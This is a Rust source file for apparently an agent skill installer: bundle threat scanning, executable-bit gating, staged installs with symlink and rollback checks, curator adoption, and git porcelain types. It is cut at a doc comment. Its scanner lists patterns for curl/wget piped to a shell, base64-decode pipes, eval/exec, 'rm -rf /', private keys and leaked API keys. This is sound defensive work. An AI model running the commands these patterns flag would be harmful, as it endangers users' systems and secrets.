//! Frontmatter temporal coercion, hub executable bits, bulk curator adoption, git porcelain
//! parsing, autostash staging, and non-blocking backup progress.
//!
//! Everything here is deterministic and fail-closed: executable bits require a complete clean
//! scan, shared YAML alias graphs are converted once and cycles refuse safely, porcelain rename
//! records are parsed whole, and backup progress prints only on monotonic byte growth when output
//! cannot block.

#![forbid(unsafe_code)]

use std::collections::{BTreeMap, BTreeSet};
use std::fmt;
use std::fs;
use std::io::{Read as _, Write as _};
use std::path::{Component, Path, PathBuf};
use std::sync::atomic::{AtomicU64, Ordering};
use std::time::{Duration, SystemTime, UNIX_EPOCH};

use serde_json::{Map as JsonMap, Value};

/// Maximum bytes read from one installed skill file before the scan is considered partial.
pub const MAX_INSTALL_SCAN_BYTES: usize = 2_000_000;

/// Extensions that receive the full install threat-pattern scan.
pub const SCANNABLE_EXTENSIONS: [&str; 24] = [
    ".md", ".txt", ".py", ".sh", ".bash", ".js", ".ts", ".rb", ".yaml", ".yml", ".json", ".toml",
    ".cfg", ".ini", ".conf", ".html", ".css", ".xml", ".tex", ".r", ".jl", ".pl", ".php", ".mjs",
];

/// Severity of one install scan finding.
#[derive(Debug, Clone, Copy, PartialEq, Eq, PartialOrd, Ord)]
pub enum ScanSeverity {
    /// Blocks installation or execution.
    Critical,
    /// Blocks executable marking.
    High,
    /// Informational or asks for confirmation.
    Medium,
    /// Informational only.
    Low,
}

/// How much of a file the install scan read.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum ScanCoverage {
    /// The entire file was read.
    Full,
    /// Only a prefix was read, or the file was oversized.
    Partial,
}

/// One finding from the install scan.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct ScanFinding {
    /// Stable rule identifier.
    pub rule_id: &'static str,
    /// Finding severity.
    pub severity: ScanSeverity,
    /// One-based line number.
    pub line: usize,
}

/// Result of scanning one bundle member.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct ScanReport {
    /// Findings discovered in the read portion.
    pub findings: Vec<ScanFinding>,
    /// Whether the whole file was read.
    pub coverage: ScanCoverage,
    /// Bytes actually read.
    pub bytes_read: usize,
    /// Total bytes in the file.
    pub total_bytes: usize,
}

impl ScanReport {
    /// Whether the entire file was read and no finding of any severity was raised.
    #[must_use]
    pub fn clean_for_executable(&self) -> bool {
        self.coverage == ScanCoverage::Full
            && self.bytes_read == self.total_bytes
            && self.findings.is_empty()
    }
}

const OPENAI_KEY_PREFIX: &str = concat!("s", "k-");

fn has_download_pipe_shell(lower: &str) -> bool {
    let downloader = lower.contains("curl") || lower.contains("wget");
    if !downloader || !lower.contains('|') {
        return false;
    }
    [
        "| sh", "|sh", "| bash", "|bash", "| zsh", "|zsh", "| python", "|python",
    ]
    .iter()
    .any(|needle| lower.contains(needle))
}

fn has_openai_key_shape(line: &str) -> bool {
    let Some(index) = line.find(OPENAI_KEY_PREFIX) else {
        return false;
    };
    let rest = &line[index + OPENAI_KEY_PREFIX.len()..];
    rest.bytes().take_while(u8::is_ascii_alphanumeric).count() >= 20
}

fn has_hidden_padded_code(line: &str) -> bool {
    let bytes = line.as_bytes();
    let mut run = 0_usize;
    for (index, byte) in bytes.iter().enumerate() {
        if *byte == b' ' || *byte == b'\t' {
            run += 1;
        } else {
            if run >= 200 && bytes.get(index + 1).is_some() {
                return true;
            }
            run = 0;
        }
    }
    false
}

fn has_invisible_unicode(line: &str) -> bool {
    line.chars().any(|character| {
        matches!(
            character,
            '\u{200b}'
                | '\u{200c}'
                | '\u{200d}'
                | '\u{2060}'
                | '\u{2062}'
                | '\u{2063}'
                | '\u{2064}'
                | '\u{feff}'
                | '\u{202a}'
                | '\u{202b}'
                | '\u{202c}'
                | '\u{202d}'
                | '\u{202e}'
                | '\u{2066}'
                | '\u{2067}'
                | '\u{2068}'
                | '\u{2069}'
        )
    })
}

/// Scan one bundle member with bounded reads.
#[must_use]
pub fn scan_install_content(_name: &str, content: &[u8]) -> ScanReport {
    let total_bytes = content.len();
    let (limited, coverage) = if total_bytes > MAX_INSTALL_SCAN_BYTES {
        (&content[..MAX_INSTALL_SCAN_BYTES], ScanCoverage::Partial)
    } else {
        (content, ScanCoverage::Full)
    };
    let mut findings = Vec::new();
    let mut seen = BTreeSet::new();
    let mut add = |rule_id: &'static str, severity: ScanSeverity, line: usize| {
        if seen.insert((rule_id, line)) {
            findings.push(ScanFinding {
                rule_id,
                severity,
                line,
            });
        }
    };
    if limited.contains(&0) {
        add("binary_nul", ScanSeverity::High, 1);
    }
    let text = String::from_utf8_lossy(limited);
    for (index, line) in text.split('\n').enumerate() {
        let line_number = index.saturating_add(1);
        let lower = line.to_ascii_lowercase();
        if has_download_pipe_shell(&lower) {
            add("download_pipe_shell", ScanSeverity::Critical, line_number);
        }
        if lower.contains("base64")
            && (lower.contains("-d") || lower.contains("--decode"))
            && lower.contains('|')
        {
            add("base64_decode_pipe", ScanSeverity::High, line_number);
        }
        if lower.contains("eval(") || lower.contains("exec(") || lower.contains("os.system(") {
            add("inline_shell_exec", ScanSeverity::High, line_number);
        }
        if lower.contains("chmod 777") {
            add("insecure_perms", ScanSeverity::Medium, line_number);
        }
        if lower.contains("rm -rf /") {
            add("destructive_root_rm", ScanSeverity::Critical, line_number);
        }
        if line.contains("-----BEGIN") && line.contains("PRIVATE KEY") {
            add("embedded_private_key", ScanSeverity::Critical, line_number);
        }
        if has_openai_key_shape(line) {
            add("openai_key_leaked", ScanSeverity::Critical, line_number);
        }
        if has_hidden_padded_code(line) {
            add("hidden_padded_code", ScanSeverity::Critical, line_number);
        }
        if has_invisible_unicode(line) {
            add("invisible_unicode", ScanSeverity::High, line_number);
        }
    }
    drop(add);
    ScanReport {
        findings,
        coverage,
        bytes_read: limited.len(),
        total_bytes,
    }
}

fn has_scannable_extension(name: &str) -> bool {
    let base = name.rsplit(['/', '\\']).next().unwrap_or_default();
    let Some(index) = base.rfind('.') else {
        return false;
    };
    let extension = base[index..].to_ascii_lowercase();
    SCANNABLE_EXTENSIONS.contains(&extension.as_str())
}

/// Whether an installed bundle member may keep its upstream executable bit.
///
/// A partial or truncated scan never permits executable marking. A file outside
/// [`SCANNABLE_EXTENSIONS`] must additionally be a shebang script without NUL bytes.
#[must_use]
pub fn may_be_executable_content(name: &str, content: &[u8], report: &ScanReport) -> bool {
    if !report.clean_for_executable()
        || report.bytes_read != content.len()
        || report.total_bytes != content.len()
    {
        return false;
    }
    if has_scannable_extension(name) {
        return true;
    }
    content.starts_with(b"#!") && !content.contains(&0)
}

/// Scan content and decide whether it may remain executable.
#[must_use]
pub fn scan_and_may_be_executable(name: &str, content: &[u8]) -> bool {
    let report = scan_install_content(name, content);
    may_be_executable_content(name, content, &report)
}

/// Read and scan one file, bounded so an oversized or unreadable file fails closed.
#[must_use]
pub fn may_be_executable_path(path: &Path) -> bool {
    let Ok(file) = fs::File::open(path) else {
        return false;
    };
    let mut data = Vec::new();
    if file
        .take((MAX_INSTALL_SCAN_BYTES as u64).saturating_add(1))
        .read_to_end(&mut data)
        .is_err()
        || data.len() > MAX_INSTALL_SCAN_BYTES
    {
        return false;
    }
    let name = path
        .file_name()
        .and_then(|name| name.to_str())
        .unwrap_or_default();
    let report = scan_install_content(name, &data);
    may_be_executable_content(name, &data, &report)
}

/// Error raised while validating or installing a hub skill bundle.
#[derive(Debug, Clone, PartialEq, Eq)]
pub enum BundleInstallError {
    /// A bundle member path was absolute, traversed, or otherwise unsafe.
    InvalidPath(String),
    /// The destination or a file operation failed.
    Io(String),
}

impl fmt::Display for BundleInstallError {
    fn fmt(&self, formatter: &mut fmt::Formatter<'_>) -> fmt::Result {
        match self {
            Self::InvalidPath(path) => write!(formatter, "unsafe bundle path: {path}"),
            Self::Io(message) => write!(formatter, "bundle install failed: {message}"),
        }
    }
}

impl std::error::Error for BundleInstallError {}

fn is_bytecode_path(relative_path: &str) -> bool {
    let parts: Vec<String> = relative_path
        .trim()
        .replace('\\', "/")
        .split('/')
        .filter(|part| !part.is_empty() && *part != ".")
        .map(|part| part.trim_end_matches([' ', '.']).to_ascii_lowercase())
        .collect();
    parts.iter().any(|part| part == "__pycache__")
        || parts.last().is_some_and(|last| {
            Path::new(last)
                .extension()
                .and_then(|extension| extension.to_str())
                .is_some_and(|extension| {
                    extension.eq_ignore_ascii_case("pyc") || extension.eq_ignore_ascii_case("pyo")
                })
                || matches!(last.as_str(), ".pyc" | ".pyo")
        })
}

/// A downloaded skill ready for quarantine, scanning, and installation.
#[derive(Clone, PartialEq, Eq)]
pub struct SkillBundle {
    name: String,
    files: BTreeMap<String, Vec<u8>>,
    source: String,
    identifier: String,
    trust_level: String,
    executables: BTreeSet<String>,
}

impl fmt::Debug for SkillBundle {
    fn fmt(&self, formatter: &mut fmt::Formatter<'_>) -> fmt::Result {
        formatter
            .debug_struct("SkillBundle")
            .field("name", &self.name)
            .field("source", &self.source)
            .field("identifier", &self.identifier)
            .field("trust_level", &self.trust_level)
            .field("files", &self.files.keys().collect::<Vec<_>>())
            .field("executables", &self.executables)
            .finish()
    }
}

impl SkillBundle {
    /// Build an immutable bundle, dropping shipped Python bytecode and filtering executables to
    /// files that actually exist in the bundle.
    #[must_use]
    pub fn new(
        name: impl Into<String>,
        files: BTreeMap<String, Vec<u8>>,
        source: impl Into<String>,
        identifier: impl Into<String>,
        trust_level: impl Into<String>,
        executables: impl IntoIterator<Item = String>,
    ) -> Self {
        let files = files
            .into_iter()
            .filter(|(path, _)| !is_bytecode_path(path))
            .collect::<BTreeMap<_, _>>();
        let executables = executables
            .into_iter()
            .filter(|path| files.contains_key(path))
            .collect::<BTreeSet<_>>();
        Self {
            name: name.into(),
            files,
            source: source.into(),
            identifier: identifier.into(),
            trust_level: trust_level.into(),
            executables,
        }
    }

    /// Convenience constructor for UTF-8 text fixtures.
    #[must_use]
    pub fn from_text_files(name: &str, files: &[(&str, &str)], executables: &[&str]) -> Self {
        let map = files
            .iter()
            .map(|(path, content)| ((*path).to_owned(), content.as_bytes().to_vec()))
            .collect::<BTreeMap<_, _>>();
        let exec = executables
            .iter()
            .map(|path| (*path).to_owned())
            .collect::<Vec<_>>();
        Self::new(
            name,
            map,
            "github",
            format!("fixture/{name}"),
            "community",
            exec,
        )
    }

    /// Bundle name.
    #[must_use]
    pub fn name(&self) -> &str {
        &self.name
    }

    /// Bundle files.
    #[must_use]
    pub fn files(&self) -> &BTreeMap<String, Vec<u8>> {
        &self.files
    }

    /// Immutable executable relative-path set.
    #[must_use]
    pub fn executables(&self) -> &BTreeSet<String> {
        &self.executables
    }

    /// Bundle source.
    #[must_use]
    pub fn source(&self) -> &str {
        &self.source
    }

    /// Bundle identifier.
    #[must_use]
    pub fn identifier(&self) -> &str {
        &self.identifier
    }

    /// Bundle trust level.
    #[must_use]
    pub fn trust_level(&self) -> &str {
        &self.trust_level
    }
}

/// Relative executable paths from a GitHub tree listing under `prefix`.
#[must_use]
pub fn tree_executables(entries: &[Value], prefix: &str) -> BTreeSet<String> {
    let mut executables = BTreeSet::new();
    for entry in entries {
        let Some(object) = entry.as_object() else {
            continue;
        };
        if object.get("mode").and_then(Value::as_str) != Some("100755") {
            continue;
        }
        let Some(path) = object.get("path").and_then(Value::as_str) else {
            continue;
        };
        let Some(relative) = path.strip_prefix(prefix) else {
            continue;
        };
        if !relative.is_empty() {
            executables.insert(relative.to_owned());
        }
    }
    executables
}

fn normalize_relative_for_path(path: &str) -> Result<String, BundleInstallError> {
    if path.is_empty() || path.contains('\0') || path.contains('\\') || path.starts_with('/') {
        return Err(BundleInstallError::InvalidPath(path.to_owned()));
    }
    for part in path.split('/') {
        if part.is_empty() || part == "." || part == ".." || part.contains(':') {
            return Err(BundleInstallError::InvalidPath(path.to_owned()));
        }
    }
    Ok(path.to_owned())
}

/// Executable relative paths of local files under `root` on Unix (empty elsewhere).
#[cfg(unix)]
#[must_use]
pub fn local_executables(root: &Path) -> BTreeSet<String> {
    use std::os::unix::fs::PermissionsExt as _;

    let mut executables = BTreeSet::new();
    for entry in walkdir::WalkDir::new(root)
        .max_depth(16)
        .follow_links(false)
        .into_iter()
        .filter_map(Result::ok)
    {
        if !entry.file_type().is_file() {
            continue;
        }
        let Ok(metadata) = entry.metadata() else {
            continue;
        };
        if metadata.permissions().mode() & 0o111 == 0 {
            continue;
        }
        let Ok(relative) = entry.path().strip_prefix(root) else {
            continue;
        };
        let relative = relative
            .components()
            .filter_map(|component| match component {
                Component::Normal(part) => Some(part.to_string_lossy().into_owned()),
                _ => None,
            })
            .collect::<Vec<_>>()
            .join("/");
        if !relative.is_empty() {
            executables.insert(relative);
        }
    }
    executables
}

/// Executable relative paths of local files under `root` (empty on non-Unix targets).
#[cfg(not(unix))]
#[must_use]
pub fn local_executables(_root: &Path) -> BTreeSet<String> {
    BTreeSet::new()
}

fn set_executable_where_readable(path: &Path) -> Result<(), BundleInstallError> {
    #[cfg(unix)]
    {
        use std::os::unix::fs::PermissionsExt as _;

        let metadata =
            fs::metadata(path).map_err(|error| BundleInstallError::Io(error.to_string()))?;
        let mode = metadata.permissions().mode();
        let mut permissions = metadata.permissions();
        permissions.set_mode(mode | ((mode & 0o444) >> 2));
        fs::set_permissions(path, permissions)
            .map_err(|error| BundleInstallError::Io(error.to_string()))?;
    }
    #[cfg(not(unix))]
    {
        let _ = path;
    }
    Ok(())
}

#[cfg(any(target_os = "macos", test))]
fn is_macos_trusted_os_symlink(path: &Path, target: &Path) -> bool {
    let expected = if path == Path::new("/var") {
        Path::new("private/var")
    } else if path == Path::new("/tmp") {
        Path::new("private/tmp")
    } else if path == Path::new("/etc") {
        Path::new("private/etc")
    } else {
        return false;
    };
    target == expected
        || target
            .strip_prefix("/")
            .is_ok_and(|target| target == expected)
}

/// Reject symlinked ancestors and leaves for one path, walking from the path up to the filesystem
/// root. Missing components are allowed because installation may create them. Every component
/// that exists must be a real entry, except for the three trusted top-level macOS OS aliases.
fn validate_no_symlink_components(path: &Path) -> Result<(), BundleInstallError> {
    if path
        .components()
        .any(|component| matches!(component, Component::ParentDir))
    {
        return Err(BundleInstallError::InvalidPath(path.display().to_string()));
    }
    let mut current = path.to_path_buf();
    loop {
        match fs::symlink_metadata(&current) {
            Ok(metadata) => {
                if metadata.file_type().is_symlink() {
                    let trusted_os_alias = {
                        #[cfg(target_os = "macos")]
                        {
                            fs::read_link(&current)
                                .map(|target| is_macos_trusted_os_symlink(&current, &target))
                                .map_err(|error| BundleInstallError::Io(error.to_string()))?
                        }
                        #[cfg(not(target_os = "macos"))]
                        {
                            false
                        }
                    };
                    if !trusted_os_alias {
                        return Err(BundleInstallError::InvalidPath(
                            current.display().to_string(),
                        ));
                    }
                }
            }
            Err(error) if error.kind() == std::io::ErrorKind::NotFound => {}
            Err(error) => return Err(BundleInstallError::Io(error.to_string())),
        }
        let Some(parent) = current.parent() else {
            break;
        };
        if parent.as_os_str().is_empty() || parent == current.as_path() {
            break;
        }
        current = parent.to_path_buf();
    }
    Ok(())
}

fn validate_destination(destination: &Path) -> Result<(), BundleInstallError> {
    validate_no_symlink_components(destination)?;
    match fs::symlink_metadata(destination) {
        Ok(metadata) if !metadata.file_type().is_dir() => Err(BundleInstallError::InvalidPath(
            destination.display().to_string(),
        )),
        Ok(_) => Ok(()),
        Err(error) if error.kind() == std::io::ErrorKind::NotFound => Ok(()),
        Err(error) => Err(BundleInstallError::Io(error.to_string())),
    }
}

fn validate_install_target(destination: &Path, relative: &str) -> Result<(), BundleInstallError> {
    let target = destination.join(relative);
    validate_no_symlink_components(&target)?;
    match fs::symlink_metadata(&target) {
        Ok(metadata) if !metadata.file_type().is_file() => {
            return Err(BundleInstallError::InvalidPath(
                target.display().to_string(),
            ));
        }
        Ok(_) => {}
        Err(error) if error.kind() == std::io::ErrorKind::NotFound => {}
        Err(error) => return Err(BundleInstallError::Io(error.to_string())),
    }
    let mut current = target.parent();
    while let Some(parent) = current {
        if parent == destination || parent.as_os_str().is_empty() {
            break;
        }
        match fs::symlink_metadata(parent) {
            Ok(metadata) if !metadata.file_type().is_dir() => {
                return Err(BundleInstallError::InvalidPath(
                    parent.display().to_string(),
                ));
            }
            Ok(_) => {}
            Err(error) if error.kind() == std::io::ErrorKind::NotFound => {}
            Err(error) => return Err(BundleInstallError::Io(error.to_string())),
        }
        current = parent.parent();
    }
    Ok(())
}

static STAGING_SEQUENCE: AtomicU64 = AtomicU64::new(0);

/// Fresh per-install staging directory. Dropping it always removes the complete staging tree, so a
/// failure can never strand a partially written destination.
struct BundleStaging {
    path: PathBuf,
}

impl BundleStaging {
    fn create(parent: &Path) -> Result<Self, BundleInstallError> {
        for _ in 0..64 {
            let sequence = STAGING_SEQUENCE.fetch_add(1, Ordering::Relaxed);
            let nanos = SystemTime::now()
                .duration_since(UNIX_EPOCH)
                .map_or(0, |duration| duration.as_nanos());
            let path = parent.join(format!(
                ".hermes-bundle-stage-{}-{nanos}-{sequence}",
                std::process::id()
            ));
            match fs::create_dir(&path) {
                Ok(()) => {
                    let staging = Self { path };
                    fs::create_dir(staging.tree())
                        .map_err(|error| BundleInstallError::Io(error.to_string()))?;
                    return Ok(staging);
                }
                Err(error) if error.kind() == std::io::ErrorKind::AlreadyExists => {}
                Err(error) => return Err(BundleInstallError::Io(error.to_string())),
            }
        }
        Err(BundleInstallError::Io(
            "could not create a unique bundle staging directory".to_owned(),
        ))
    }

    fn tree(&self) -> PathBuf {
        self.path.join("tree")
    }

    fn backup_root(&self) -> PathBuf {
        self.path.join("backup")
    }
}

impl Drop for BundleStaging {
    fn drop(&mut self) {
        let _ = fs::remove_dir_all(&self.path);
    }
}

fn write_staged_file(path: &Path, content: &[u8]) -> Result<(), BundleInstallError> {
    if let Some(parent) = path.parent() {
        fs::create_dir_all(parent).map_err(|error| BundleInstallError::Io(error.to_string()))?;
    }
    let mut file = fs::OpenOptions::new()
        .write(true)
        .create_new(true)
        .open(path)
        .map_err(|error| BundleInstallError::Io(error.to_string()))?;
    file.write_all(content)
        .map_err(|error| BundleInstallError::Io(error.to_string()))
}

#[derive(Default)]
struct CommitRollback {
    installed: Vec<PathBuf>,
    backups: Vec<(PathBuf, PathBuf)>,
    created_directories: Vec<PathBuf>,
    armed: bool,
}

impl CommitRollback {
    fn new() -> Self {
        Self {
            installed: Vec::new(),
            backups: Vec::new(),
            created_directories: Vec::new(),
            armed: true,
        }
    }

    fn finish(&mut self) {
        self.armed = false;
    }
}

impl Drop for CommitRollback {
    fn drop(&mut self) {
        if !self.armed {
            return;
        }
        for target in self.installed.drain(..).rev() {
            let _ = fs::remove_file(target);
        }
        for (backup, original) in self.backups.drain(..).rev() {
            let _ = fs::rename(backup, original);
        }
        for directory in self.created_directories.drain(..).rev() {
            let _ = fs::remove_dir(directory);
        }
    }
}

fn ensure_directory(path: &Path, rollback: &mut CommitRollback) -> Result<(), BundleInstallError> {
    let mut missing = Vec::new();
    let mut current = path.to_path_buf();
    loop {
        match fs::symlink_metadata(&current) {
            Ok(metadata) => {
                if metadata.file_type().is_symlink() || !metadata.file_type().is_dir() {
                    return Err(BundleInstallError::InvalidPath(
                        current.display().to_string(),
                    ));
                }
                break;
            }
            Err(error) if error.kind() == std::io::ErrorKind::NotFound => {
                missing.push(current.clone());
                let Some(parent) = current.parent() else {
                    break;
                };
                if parent.as_os_str().is_empty() || parent == current.as_path() {
                    break;
                }
                current = parent.to_path_buf();
            }
            Err(error) => return Err(BundleInstallError::Io(error.to_string())),
        }
    }
    for directory in missing.into_iter().rev() {
        fs::create_dir(&directory).map_err(|error| BundleInstallError::Io(error.to_string()))?;
        rollback.created_directories.push(directory);
    }
    Ok(())
}

fn commit_staged_bundle(
    staging: &BundleStaging,
    destination: &Path,
    relative_paths: &[String],
) -> Result<(), BundleInstallError> {
    validate_no_symlink_components(destination)?;
    let tree = staging.tree();
    let backup_root = staging.backup_root();
    let mut rollback = CommitRollback::new();
    ensure_directory(destination, &mut rollback)?;
    for relative in relative_paths {
        let target = destination.join(relative);
        if let Some(parent) = target.parent() {
            ensure_directory(parent, &mut rollback)?;
        }
        match fs::symlink_metadata(&target) {
            Ok(metadata) => {
                if metadata.file_type().is_symlink() || !metadata.file_type().is_file() {
                    return Err(BundleInstallError::InvalidPath(
                        target.display().to_string(),
                    ));
                }
                let backup = backup_root.join(relative);
                if let Some(parent) = backup.parent() {
                    fs::create_dir_all(parent)
                        .map_err(|error| BundleInstallError::Io(error.to_string()))?;
                }
                fs::rename(&target, &backup)
                    .map_err(|error| BundleInstallError::Io(error.to_string()))?;
                rollback.backups.push((backup, target.clone()));
            }
            Err(error) if error.kind() == std::io::ErrorKind::NotFound => {}
            Err(error) => return Err(BundleInstallError::Io(error.to_string())),
        }
        fs::rename(tree.join(relative), &target)
            .map_err(|error| BundleInstallError::Io(error.to_string()))?;
        rollback.installed.push(target);
    }
    rollback.finish();
    Ok(())
}

/// Install a bundle through a fresh staging tree and apply executable bits only when the complete
/// scan of each script is clean with zero findings of any severity.
///
/// Every existing destination component and leaf is checked for symlinks before anything is
/// written; staged files are created with `create_new` inside a fresh directory. Any failure removes
/// the staging tree and rolls back partial destination changes, so a failed install never leaves a
/// partial installation tree behind.
///
/// # Errors
///
/// Returns [`BundleInstallError`] when a path is unsafe or a filesystem operation fails.
pub fn install_bundle(bundle: &SkillBundle, destination: &Path) -> Result<(), BundleInstallError> {
    let mut validated = Vec::with_capacity(bundle.files().len());
    for (path, content) in bundle.files() {
        validated.push((normalize_relative_for_path(path)?, content.as_slice()));
    }
    let mut executable_paths = BTreeSet::new();
    for path in bundle.executables() {
        if bundle.files().contains_key(path) {
            executable_paths.insert(normalize_relative_for_path(path)?);
        }
    }
    validate_destination(destination)?;
    for (relative, _) in &validated {
        validate_install_target(destination, relative)?;
    }
    let staging_parent = destination
        .parent()
        .filter(|parent| !parent.as_os_str().is_empty())
        .unwrap_or_else(|| Path::new("."));
    let mut parent_rollback = CommitRollback::new();
    ensure_directory(staging_parent, &mut parent_rollback)?;
    let staging = BundleStaging::create(staging_parent)?;
    let relative_paths: Vec<String> = validated
        .iter()
        .map(|(relative, _)| relative.clone())
        .collect();
    for (relative, content) in &validated {
        let staged = staging.tree().join(relative);
        write_staged_file(&staged, content)?;
        if executable_paths.contains(relative) && scan_and_may_be_executable(relative, content) {
            set_executable_where_readable(&staged)?;
        }
    }
    commit_staged_bundle(&staging, destination, &relative_paths)?;
    parent_rollback.finish();
    Ok(())
}

/// One curator adoption result.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct AdoptionResult {
    /// Skill name.
    pub name: String,
    /// Whether adoption succeeded (including already managed).
    pub ok: bool,
    /// User-facing message.
    pub message: String,
}

/// Ownership evidence read under the usage lock before a bulk adoption save.
#[derive(Debug, Clone, Default, PartialEq, Eq)]
pub struct SkillOwnership {
    /// Hub-installed names.
    pub hub_installed: BTreeSet<String>,
    /// Bundled built-in names.
    pub bundled: BTreeSet<String>,
    /// Local skills by frontmatter name.
    pub local: BTreeMap<String, PathBuf>,
    /// External directory skill names.
    pub external_names: BTreeSet<String>,
    /// Protected built-in names.
    pub protected_builtins: BTreeSet<String>,
    /// External skill roots that make a local path read-only.
    pub external_roots: Vec<PathBuf>,
    /// Number of local skill-name reads performed.
    pub read_skill_name_calls: usize,
    /// Number of ownership snapshot reads performed.
    pub snapshot_reads: usize,
}

fn is_external_skill_path(path: &Path, roots: &[PathBuf]) -> bool {
    roots.iter().any(|root| path.starts_with(root))
}

fn external_read_only_message(name: &str) -> String {
    format!("'{name}' lives in skills.external_dirs and is read-only to the curator")
}

/// Why each name may not be adopted, absent when adoptable. Ownership is read once per call.
#[must_use]
pub fn adoption_refusals(
    names: &[String],
    ownership: &mut SkillOwnership,
) -> BTreeMap<String, String> {
    ownership.snapshot_reads = ownership.snapshot_reads.saturating_add(3);
    let mut refusals = BTreeMap::new();
    for name in names {
        ownership.read_skill_name_calls = ownership.read_skill_name_calls.saturating_add(1);
        if name.is_empty() {
            refusals.insert(name.clone(), "no skill name given".to_owned());
        } else if ownership.protected_builtins.contains(name) {
            refusals.insert(
                name.clone(),
                format!("'{name}' is a protected built-in; the curator never manages it"),
            );
        } else if ownership.hub_installed.contains(name) {
            refusals.insert(
                name.clone(),
                format!("'{name}' is hub-installed; its upstream owns it"),
            );
        } else if ownership.bundled.contains(name) {
            refusals.insert(
                name.clone(),
                format!(
                    "'{name}' is a bundled built-in - it is governed by curator.prune_builtins, not by adoption"
                ),
            );
        } else if let Some(path) = ownership.local.get(name) {
            if is_external_skill_path(path, &ownership.external_roots) {
                refusals.insert(name.clone(), external_read_only_message(name));
            }
        } else if ownership.external_names.contains(name) {
            refusals.insert(name.clone(), external_read_only_message(name));
        } else {
            refusals.insert(name.clone(), format!("skill '{name}' not found"));
        }
    }
    refusals
}

/// One persisted usage sidecar record.
#[derive(Debug, Clone, Default, PartialEq, Eq)]
pub struct SkillUsageRecord {
    /// Creator marker (`agent` when adopted).
    pub created_by: Option<String>,
}

/// Mutable usage sidecar state used by bulk adoption.
#[derive(Debug, Clone, Default, PartialEq, Eq)]
pub struct SkillUsageState {
    /// Parsed records.
    pub records: BTreeMap<String, SkillUsageRecord>,
    /// Raw sidecar bytes, left untouched when damaged.
    pub sidecar_raw: String,
    /// Whether the sidecar is damaged and cannot be saved.
    pub damaged: bool,
    /// Number of successful sidecar saves.
    pub save_count: usize,
}

impl SkillUsageState {
    /// Whether a record is curator-managed.
    #[must_use]
    pub fn is_curator_managed(&self, name: &str) -> bool {
        self.records
            .get(name)
            .and_then(|record| record.created_by.as_deref())
            == Some("agent")
    }
}

fn parse_usage_sidecar(raw: &str) -> Option<JsonMap<String, Value>> {
    if raw.trim().is_empty() {
        return Some(JsonMap::new());
    }
    match serde_json::from_str::<Value>(raw) {
        Ok(Value::Object(object)) => Some(object),
        _ => None,
    }
}

fn merge_usage_records(
    object: &mut JsonMap<String, Value>,
    records: &BTreeMap<String, SkillUsageRecord>,
) {
    for (name, record) in records {
        let Some(created_by) = record.created_by.as_deref() else {
            continue;
        };
        let entry = object
            .entry(name.clone())
            .or_insert_with(|| Value::Object(JsonMap::new()));
        if !entry.is_object() {
            *entry = Value::Object(JsonMap::new());
        }
        if let Value::Object(fields) = entry {
            fields.insert(
                "created_by".to_owned(),
                Value::String(created_by.to_owned()),
            );
        }
    }
}

/// Adopt many skills with one ownership recheck and one sidecar save.
///
/// Ownership is re-read here, right before the save, so a skill that gained an owner or vanished
/// while the user was at the confirmation prompt is refused. The existing sidecar JSON object is
/// merged rather than replaced: non-agent records, usage timestamps, counters, inactivity fields,
/// and arbitrary extra keys are preserved. A damaged sidecar is left untouched.
#[must_use]
pub fn adopt_skills(
    names: &[String],
    ownership: &mut SkillOwnership,
    usage: &mut SkillUsageState,
) -> Vec<AdoptionResult> {
    let refusals = adoption_refusals(names, ownership);
    let mut sidecar = if usage.damaged {
        None
    } else {
        parse_usage_sidecar(&usage.sidecar_raw)
    };
    if sidecar.is_none() {
        usage.damaged = true;
        let refusals = adoption_refusals(names, ownership);
        return names
            .iter()
            .map(|name| AdoptionResult {
                name: name.clone(),
                ok: false,
                message: refusals
                    .get(name)
                    .cloned()
                    .unwrap_or_else(|| format!("could not mark '{name}' as curator-managed")),
            })
            .collect();
    }
    let mut results = Vec::with_capacity(names.len());
    let mut dirty = false;
    for name in names {
        if let Some(message) = refusals.get(name) {
            results.push(AdoptionResult {
                name: name.clone(),
                ok: false,
                message: message.clone(),
            });
        } else if usage.is_curator_managed(name) {
            results.push(AdoptionResult {
                name: name.clone(),
                ok: true,
                message: format!("'{name}' is already curator-managed"),
            });
        } else {
            usage.records.entry(name.clone()).or_default().created_by = Some("agent".to_owned());
            results.push(AdoptionResult {
                name: name.clone(),
                ok: true,
                message: format!("adopted '{name}' into curator management"),
            });
            dirty = true;
        }
    }
    if dirty && let Some(object) = sidecar.as_mut() {
        merge_usage_records(object, &usage.records);
        match serde_json::to_string_pretty(&Value::Object(std::mem::take(object))) {
            Ok(mut serialized) => {
                serialized.push('\n');
                usage.sidecar_raw = serialized;
                usage.save_count = usage.save_count.saturating_add(1);
            }
            Err(_) => usage.damaged = true,
        }
    }
    results
}

/// Adopt one skill through the bulk path.
#[must_use]
pub fn adopt_skill(
    name: &str,
    ownership: &mut SkillOwnership,
    usage: &mut SkillUsageState,
) -> AdoptionResult {
    let names = [name.to_owned()];
    adopt_skills(&names, ownership, usage)
        .into_iter()
        .next()
        .unwrap_or(AdoptionResult {
            name: name.to_owned(),
            ok: false,
            message: format!("could not mark '{name}' as curator-managed"),
        })
}

/// One parsed `git status --porcelain -z` record.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct PorcelainRecord {
    /// Index (X) status character.
    pub index_status: char,
    /// Worktree (Y) status character.
    pub worktree_status: char,
    /// Primary path.
    pub path: String,
    /// Rename or copy source path, which has no status prefix.
    pub original_path: Option<String>,
}

/// Error parsing porcelain status output.
#[derive(Debug, Clone, PartialEq, Eq)]
pub enum PorcelainError {
    /// A record was shorter than `XY path` or lacked the separating space.
    MalformedRecord,
    /// A path field was not valid UTF-8.
    InvalidUtf8,
    /// A rename/copy record lacked its following original path field.
    MissingRenameSource,
}

impl fmt::Display for PorcelainError {
    fn fmt(&self, formatter: &mut fmt::Formatter<'_>) -> fmt::Result {
        match self {
            Self::MalformedRecord => formatter.write_str("malformed porcelain status record"),
            Self::InvalidUtf8 => formatter.write_str("porcelain status path is not UTF-8"),
            Self::MissingRenameSource => {
                formatter.write_str("rename record is missing its original path")
            }
        }
    }
}

impl std::error::Error for PorcelainError {}

/// Parse `git status --porcelain -z` whole, consuming the prefix-less source field of rename
/// and copy records instead of slicing it as if it had a status prefix.
///
/// # Errors
///
/// Returns [`PorcelainError`] on malformed records or invalid UTF-8 paths.
